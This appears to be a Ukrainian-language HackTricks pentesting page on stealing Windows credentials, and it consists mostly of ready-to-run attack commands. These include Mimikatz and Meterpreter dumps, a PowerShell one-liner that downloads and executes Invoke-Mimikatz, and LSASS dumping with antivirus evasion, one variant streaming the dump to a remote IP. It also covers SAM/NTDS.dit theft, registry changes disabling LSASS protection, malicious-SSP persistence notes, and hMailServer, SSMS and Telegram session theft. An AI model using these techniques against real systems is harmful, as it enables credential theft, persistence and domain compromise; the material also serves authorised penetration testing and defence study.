# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Викрадення облікових даних Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Облікові дані: Mimikatz

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Дізнайтеся, що ще може робити Mimikatz, на** [**цій сторінці**](credentials-mimikatz.md).

### <span class="translation-source-anchor" id="invoke-mimikatz"></span>Запуск Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Дізнайтеся тут про деякі можливі засоби захисту облікових даних.**](credentials-protections.md) **Ці засоби захисту можуть завадити Mimikatz отримати деякі облікові дані.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Облікові дані за допомогою Meterpreter

Скористайтеся [**модулем облікових даних**](https://github.com/carlospolop/MSF-Credentials) **, який** я створив, щоб **шукати паролі та хеші** на системі жертви.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>Обхід антивірусу

### Procdump + Mimikatz

Оскільки **Procdump від** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**є легітимним інструментом Microsoft**, Defender його не виявляє.\
За допомогою цього інструмента можна **створити дамп процесу lsass**, **завантажити дамп** і **витягти** з нього **облікові дані локально** .

Також можна скористатися [SharpDump](https://github.com/GhostPack/SharpDump).

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Цей процес автоматизовано за допомогою [SprayKatz](https://github.com/aas-n/spraykatz): `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Примітка**: Деякі **антивіруси** можуть **виявляти** як **шкідливе** використання **procdump.exe для створення дампа lsass.exe**, це відбувається тому, що вони **виявляють** рядки **"procdump.exe" і "lsass.exe"**. Тому **менш помітно** передати **як** **аргумент** **PID** процесу lsass.exe для procdump **замість** **назви lsass.exe.**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>Створення дампа lsass за допомогою **comsvcs.dll**

DLL-бібліотека з назвою **comsvcs.dll** , розташована в `C:\Windows\System32`, відповідає за **створення дампа пам’яті процесу** у разі аварійного завершення. Ця DLL містить **функцію** під назвою **`MiniDumpW`**, яку можна викликати за допомогою `rundll32.exe`.\
Перші два аргументи не мають значення, але третій поділено на три компоненти. Перший компонент — це ідентифікатор процесу, дамп якого потрібно створити; другий — шлях до файлу дампа, а третій має бути саме словом **full**. Інших варіантів немає.\
Після розбору цих трьох компонентів DLL створює файл дампа й записує в нього пам’ять указаного процесу.\
**comsvcs.dll** можна використовувати для створення дампа процесу lsass, тож завантажувати й запускати procdump не потрібно. Цей метод детально описано на [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup>

Для виконання використовується така команда:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Ви можете автоматизувати цей процес за допомогою** [**lssasy**](https://github.com/Hackndo/lsassy).

**Виклик за порядковим номером:** `rundll32.exe` може викликати той самий експорт `comsvcs.dll` як `#+000024`, а не називати `MiniDump`. У наведеному випадку `tasklist` і `find` визначили PID LSASS. Це змінює командний рядок, а не права доступу, потрібні для створення дампа LSASS. Файл виводу не обов’язково має розширення `.dmp`.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**Створення дампа lsass за допомогою диспетчера завдань**

1. Клацніть правою кнопкою миші панель завдань і виберіть «Диспетчер завдань»
2. Натисніть «Докладніше»
3. На вкладці «Процеси» знайдіть процес «Local Security Authority Process»
4. Клацніть правою кнопкою миші процес «Local Security Authority Process» і виберіть «Створити файл дампа».

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>Створення дампа lsass за допомогою procdump

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) — це підписаний корпорацією Microsoft виконуваний файл, що входить до набору [sysinternals](https://docs.microsoft.com/en-us/sysinternals/).

Уже наявний повний дамп аварійного завершення системи або його стиснута копія в доступній папці користувача можуть містити облікові дані для офлайн-аналізу. Назви файлів, як-от `MEMORY.DMP` і `MEMORY.7z`, є лише приводом для перевірки: встановіть походження файлів і перевірте доступ до них, не припускаючи, що вони містять придатні або актуальні облікові дані.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>Офлайн-вилучення облікових даних зі знімків віртуальних машин

Файл резервної копії віртуальної машини, який можна прочитати, може містити збережений **образ пам’яті гостьової системи**, навіть якщо немає доступу до запущеної гостьової системи чи LSASS. У VMware знайдіть метадані знімка `.vmsn` та пов’язаний із ним файл `.vmem`, якщо він є; не плутайте жоден із них із образом диска `.vmdk`. `VMkatz` аналізує знімки або вхідні дані каталогів віртуальних машин і може відновлювати з пам’яті гостьової системи [облікові дані сеансів входу Windows](credentials-mimikatz.md), як-от хеші й квитки. Він також може перевіряти віртуальні диски на наявність матеріалів SAM/LSA. Обов’язковою умовою є доступ до файлів резервної копії, а не права налагодження запущеної віртуальної машини.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

У прикладі з розділу «Контрольна точка» знімок автономної віртуальної машини дав змогу відновити NT-хеш **локального** облікового запису адміністратора. Автентифікація в домені вдалася лише після окремого підтвердження повторного використання пароля; локальний хеш із резервної копії сам по собі не є доменними обліковими даними. На хості з обмеженим обсягом пам’яті VMkatz може сканувати й вивільняти сторінки поступово, але все ж може бути доцільніше скопіювати знімок на потужніший хост для аналізу.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>Створення дампа lsass за допомогою PPLBlade

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) — це інструмент для створення дампів захищених процесів, який підтримує обфускацію дампа пам’яті та його передавання на віддалені робочі станції без збереження на диску.

**Основні функції**:

1. Обхід захисту PPL
2. Обфускація файлів дампа пам’яті для обходу механізмів виявлення Defender на основі сигнатур
3. Вивантаження дампа пам’яті за допомогою методів RAW і SMB без запису на диск (безфайловий дамп)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper — дамп LSASS на основі SSP без MiniDumpWriteDump

Ink Dragon використовує триетапний дампер під назвою **LalsDumper** , який ніколи не викликає `MiniDumpWriteDump`, тому перехоплювачі EDR для цього API не спрацьовують:<sup>[[3]](#references)</sup>

1. **Завантажувач етапу 1 (`lals.exe`)** — шукає в `fdp.dll` заповнювач із 32 малих літер `d`, замінює його абсолютним шляхом до `rtu.txt`, зберігає виправлену DLL як `nfdp.dll` і викликає `AddSecurityPackageA("nfdp","fdp")`. Це змушує **LSASS** завантажити шкідливу DLL як нового постачальника підтримки безпеки (SSP).
2. **Етап 2 у LSASS** — коли LSASS завантажує `nfdp.dll`, DLL читає `rtu.txt`, застосовує XOR до кожного байта з `0x20` і відображає декодований блок у пам’ять, перш ніж передати виконання.
3. **Дампер етапу 3** — відображене корисне навантаження повторно реалізує логіку MiniDump за допомогою **прямих системних викликів** , визначених за хешованими назвами API (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). Спеціальний експорт із назвою `Tom` відкриває `%TEMP%\<pid>.ddt`, записує стиснений дамп LSASS у файл і закриває дескриптор, щоб ексфільтрацію можна було виконати пізніше.

Примітки оператора:

* Зберігайте `lals.exe`, `fdp.dll`, `nfdp.dll` і `rtu.txt` в одному каталозі. На етапі 1 жорстко заданий заповнювач замінюється абсолютним шляхом до `rtu.txt`, тому якщо розмістити файли окремо, ланцюжок не спрацює.
* Реєстрація виконується додаванням `nfdp` до `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`. Ви можете самостійно додати це значення, щоб LSASS перезавантажував SSP під час кожного запуску.
* Файли `%TEMP%\*.ddt` — це стиснені дампи. Розпакуйте їх локально, а потім передайте Mimikatz/Volatility для вилучення облікових даних.
* Для запуску `lals.exe` потрібні права адміністратора/SeTcb, щоб `AddSecurityPackageA` виконався успішно; щойно виклик повертає результат, LSASS непомітно завантажує шахрайський SSP і виконує етап 2.
* Видалення DLL із диска не вивантажує її з LSASS. Видаліть запис реєстру й перезапустіть LSASS (перезавантажте систему) або залиште його для тривалого закріплення.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>Вивантажити хеші SAM

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>Вивантажити секрети LSA

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Вивантажити NTDS.dit із цільового контролера домену

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Вивантажити історію паролів NTDS.dit із цільового контролера домену

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Показати атрибут pwdLastSet для кожного облікового запису NTDS.dit

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>Викрадення SAM і SYSTEM

Ці файли мають бути **розташовані** в _C:\windows\system32\config\SAM_ і _C:\windows\system32\config\SYSTEM._ Але **їх не можна просто скопіювати звичайним способом** , оскільки вони захищені.

### <span class="translation-source-anchor" id="from-registry"></span>З реєстру

Найпростіший спосіб викрасти ці файли — отримати їхню копію з реєстру:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Завантажте** ці файли на свій комп’ютер із Kali та **отримайте хеші** за допомогою:

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Тіньова копія тому

За допомогою цієї служби можна копіювати захищені файли. Для цього потрібні права адміністратора.

Інший спосіб роботи з уже відкритими знімками на доступному для читання мережевому ресурсі описано в розділі [Попередні версії SMB](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### <span class="translation-source-anchor" id="using-vssadmin"></span>Використання vssadmin

Двійковий файл vssadmin доступний лише у версіях Windows Server.

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Але те саме можна зробити за допомогою **Powershell**. Ось приклад **копіювання файлу SAM** (використовується жорсткий диск «C:», а файл зберігається в C:\users\Public), але цей спосіб можна використовувати для копіювання будь-якого захищеного файлу:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Код із книги: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Нарешті, можна скористатися [**скриптом PS Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1), щоб скопіювати SAM, SYSTEM і ntds.dit.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Облікові дані Active Directory — NTDS.dit**

Файл **NTDS.dit** вважається серцем **Active Directory**: у ньому зберігаються важливі дані про об’єкти користувачів і груп, а також їхнє членство в групах. Саме тут зберігаються **хеші паролів** користувачів домену. Цей файл є базою даних **Extensible Storage Engine (ESE)** і розташований за шляхом **_%SystemRoom%/NTDS/ntds.dit_**.

У цій базі даних є три основні таблиці:

- **Таблиця даних**: у ній зберігаються відомості про такі об’єкти, як користувачі та групи.
- **Таблиця зв’язків**: у ній відстежуються зв’язки, наприклад членство в групах.
- **Таблиця SD**: у ній зберігаються **дескриптори безпеки** кожного об’єкта, що забезпечують безпеку та контроль доступу до збережених об’єктів.

У дослідженні Крістоффера Андерссона на рівні бази даних докладніше описано ці таблиці та особливості їхньої поведінки в різних версіях.<sup>[[8]](#references)</sup>

Windows використовує _Ntdsa.dll_ для взаємодії з цим файлом, а він використовується процесом _lsass.exe_. Тоді **частина** файлу **NTDS.dit** може міститися **у пам’яті `lsass`** (імовірно, там можна знайти дані, до яких зверталися нещодавно, завдяки підвищенню продуктивності за допомогою **кешу**).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>Розшифрування хешів у NTDS.dit

Хеш шифрується тричі:

1. Розшифруйте ключ шифрування паролів (**PEK**) за допомогою **BOOTKEY** і **RC4**.
2. Розшифруйте **хеш** за допомогою **PEK** і **RC4**.
3. Розшифруйте **хеш** за допомогою **DES**.

Значення **PEK** є **однаковим на кожному контролері домену**, але воно **зашифроване** у файлі **NTDS.dit** за допомогою специфічного для контролера домену **BOOTKEY** із вулика **SYSTEM** цього контролера домену. Отже, для отримання облікових даних потрібні і **NTDS.dit** , і **SYSTEM** (`C:\Windows\System32\config\SYSTEM`).

Окрема [техніка перенаправлення таблиці дескрипторів ядра](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) дає змогу скопіювати вже відкритий файловий об’єкт NTDS без VSS, але для цього потрібна примітива довільного читання/запису в ядрі контролера домену.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Копіювання NTDS.dit за допомогою Ntdsutil

Доступно починаючи з Windows Server 2008.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

Також можна скористатися прийомом із [**тіньовою копією тому**](#stealing-sam-and-system), щоб скопіювати файл **ntds.dit** . Пам’ятайте, що вам також знадобиться копія файлу **SYSTEM** (знову ж таки, [**вивантажте його з реєстру або скористайтеся прийомом із тіньовою копією тому**](#stealing-sam-and-system)).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**Видобування хешів із NTDS.dit**

Коли ви **отримали** файли **NTDS.dit** і **SYSTEM** , можна скористатися такими інструментами, як _secretsdump.py_ , щоб **видобути хеші**:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Також їх можна **видобути автоматично** , використовуючи дійсний обліковий запис адміністратора домену:

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

Для **великих файлів NTDS.dit** рекомендується використовувати для видобування [gosecretsdump](https://github.com/c-sto/gosecretsdump).

Нарешті, можна також скористатися **модулем Metasploit**: _post/windows/gather/credentials/domain_hashdump_ або **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Видобування об’єктів домену з NTDS.dit до бази даних SQLite**

Об’єкти NTDS можна видобути до бази даних SQLite за допомогою [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite). Видобуваються не лише секрети, а й усі об’єкти з їхніми атрибутами, що дає змогу додатково отримувати інформацію, якщо необроблений файл NTDS.dit уже отримано.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

Вулик `SYSTEM` необов’язковий, але дає змогу розшифрувати секрети (хеші NT і LM, додаткові облікові дані, як-от паролі у відкритому тексті, ключі Kerberos або довірчих відносин, історію паролів NT і LM). Окрім іншої інформації, видобуваються такі дані: облікові записи користувачів і комп’ютерів із їхніми хешами, прапорці UAC, час останнього входу та зміни пароля, описи облікових записів, імена, UPN, SPN, групи та рекурсивне членство в них, дерево організаційних підрозділів і членство в них, довірені домени із зазначенням типу, напряму й атрибутів довірчих відносин…

## Lazagne

Завантажте двійковий файл [тут](https://github.com/AlessandroZ/LaZagne/releases). Цей файл можна використовувати для видобування облікових даних із різних програм.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>Інші інструменти для видобування облікових даних із SAM і LSASS

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Редактор облікових даних Windows (WCE)

Цей інструмент можна використовувати для вилучення облікових даних із пам’яті. Завантажити його можна тут: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Вилучення облікових даних із файлу SAM

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Вилучення облікових даних із файлу SAM

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Завантажте його звідси:[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) і просто **запустіть** — паролі буде вилучено.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Збір даних про неактивні сеанси RDP і послаблення засобів безпеки

RAT FinalDraft від Ink Dragon містить таскер `DumpRDPHistory`, методи якого стануть у пригоді будь-якому фахівцю з тестування на проникнення:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>Збір телеметрії в стилі DumpRDPHistory

* **Цілі вихідних підключень RDP** — проаналізуйте кожен користувацький розділ реєстру за адресою `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`. У кожному підрозділі зберігаються ім’я сервера, `UsernameHint` і час останнього запису. Логіку FinalDraft можна відтворити за допомогою PowerShell:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Докази вхідних підключень RDP** — виконайте запит до журналу `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` для пошуку подій з ідентифікаторами **21** (успішний вхід) і **25** (відключення), щоб визначити, хто адміністрував цей комп’ютер:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Дізнавшись, який адміністратор домену регулярно підключається, злийте LSASS (за допомогою LalsDumper/Mimikatz), поки його сеанс у стані **відключення** ще існує. Резервний механізм CredSSP + NTLM залишає в LSASS дані перевірки та токени, які згодом можна повторно використати через SMB/WinRM, щоб отримати `NTDS.dit` або закріпитися на контролерах домену.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>Зміни реєстру, націлені на FinalDraft

Цей самий імплант також змінює кілька ключів реєстру, щоб спростити викрадення облікових даних:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` вимикає Restricted Admin для вхідних підключень RDP; це **не** дає змоги виконувати pass-the-hash у цьому режимі. Якщо задати значення `0`, на цільовому комп’ютері стане доступним Restricted Admin, але клієнт має вказати `/RestrictedAdmin` або використовувати політику, яка вимагає Restricted Admin.<sup>[[14]](#references)</sup> Самого хешу недостатньо, щоб отримати права віддаленого адміністратора; див. [передумови автентифікації RDP](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` вимикає фільтрацію токенів UAC, тож локальні адміністратори отримують необмежені токени під час мережевих підключень.
* `DSRMAdminLogonBehavior=2` дає змогу адміністратору DSRM входити в систему, коли контролер домену працює, надаючи зловмисникам ще один вбудований обліковий запис із високими привілеями.
* `RunAsPPL=0` вимикає захист LSASS PPL, значно спрощуючи доступ до пам’яті для засобів зливання даних, як-от LalsDumper.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>Облікові дані в конфігурації hMailServer (після компрометації)

Перевірте відповідні файли конфігурації `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` і `C:\ProgramData\hMailServer\hMailServer.ini` залежно від способу встановлення. Якщо значення `[Security] AdministratorPassword=` доступне для читання й не порожнє, це хеш пароля адміністратора hMailServer, а не доказ наявності пароля адміністратора Windows. Якщо цей обліковий секрет буде відновлено, перехід до облікового запису Windows потребує незалежно підтвердженого повторного використання пароля та прав на вхід.

Для інсталяцій, що використовують базу даних SQL CE, окреме значення `[Database] Password=` у файлі INI захищає базу даних. У застарілих інсталяціях це значення зашифровано алгоритмом Blowfish зі статичним ключем `THIS_KEY_IS_NOT_SECRET` і перестановкою порядку байтів у 4-байтових словах. Використайте шістнадцятковий рядок із файлу INI у цьому фрагменті коду Python:<sup>[[2]](#references)</sup>

Спершу переконайтеся, що поточний обліковий запис може читати **і файл INI, і відповідну базу даних SQL CE** `.sdf`. Пароль у файлі INI захищає базу даних; він відрізняється від хешів паролів облікових записів поштових скриньок, що зберігаються в ній. Перевіряйте або оновлюйте **копію** бази даних, яка використовується, а не робочий файл.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Маючи пароль у відкритому вигляді, скопіюйте базу даних SQL CE, щоб уникнути блокування файлу, завантажте 32-бітний постачальник даних і за потреби оновіть базу перед запитом хешів:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

У стовпці `accountpassword` використовується формат хешу hMailServer (режим hashcat `1421`). Зламаний пароль поштової скриньки дає змогу перейти до облікового запису Windows лише тоді, коли цей пароль повторно використовується для локального або доменного облікового запису, а цей обліковий запис має необхідні права на віддалений вхід.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>Перехоплення зворотного виклику входу LSA (LsaApLogonUserEx2)

Деякі інструменти перехоплюють **паролі для входу у відкритому вигляді** , перехоплюючи зворотний виклик входу LSA `LsaApLogonUserEx2`. Ідея полягає в тому, щоб перехопити або обгорнути зворотний виклик пакета автентифікації, аби облікові дані фіксувалися **під час входу** (до хешування), а потім записувалися на диск або передавалися оператору. Зазвичай це реалізується за допомогою допоміжного засобу, який впроваджується в LSA або реєструється в ньому, а потім записує кожну успішну подію інтерактивного або мережевого входу разом з ім’ям користувача, доменом і паролем.<sup>[[1]](#references)</sup>

Примітки щодо роботи:
- Щоб завантажити допоміжний засіб у шлях автентифікації, потрібні права локального адміністратора або SYSTEM.
- Перехоплені облікові дані з’являються лише під час входу (інтерактивного, через RDP, службового або мережевого — залежно від перехоплювача).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>Збережені облікові дані підключень SSMS (sqlstudio.bin)

SQL Server Management Studio (SSMS) зберігає інформацію про збережені підключення в користувацькому файлі `sqlstudio.bin`. Спеціалізовані засоби для дампу можуть розібрати цей файл і відновити збережені облікові дані SQL. У командних оболонках, які повертають лише результат виконання команд, файл часто викрадають, кодувавши його у Base64 і вивівши в stdout.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

На боці оператора відновіть файл і запустіть засіб для дампу локально, щоб відновити облікові дані:

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Викрадення сеансів браузера та файлів cookie через Chrome DevTools Protocol

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Викрадення сеансів Telegram Desktop із `tdata`

Telegram Desktop зберігає дані авторизації та стан облікового запису в каталозі **`tdata`** . Скопійований сеанс можна завантажити за допомогою сумісного інструмента для автентифікації без пароля облікового запису, доки авторизація залишається чинною; якщо ввімкнено шифрування локальних даних, викрадачеві також потрібен пароль-код. Автентифікований сеанс може надати доступ до даних про особу, метаданих діалогів і членства, повідомлень та медіафайлів для завантаження.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Виявлення та отримання

Шукайте в інстальованих і портативних каталогах; назви пакетів Microsoft Store відрізняються, тому перелічіть каталоги пакетів, що містять `TelegramMessenge`, і перевірте їхнє піддерево `LocalCache\Roaming`.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

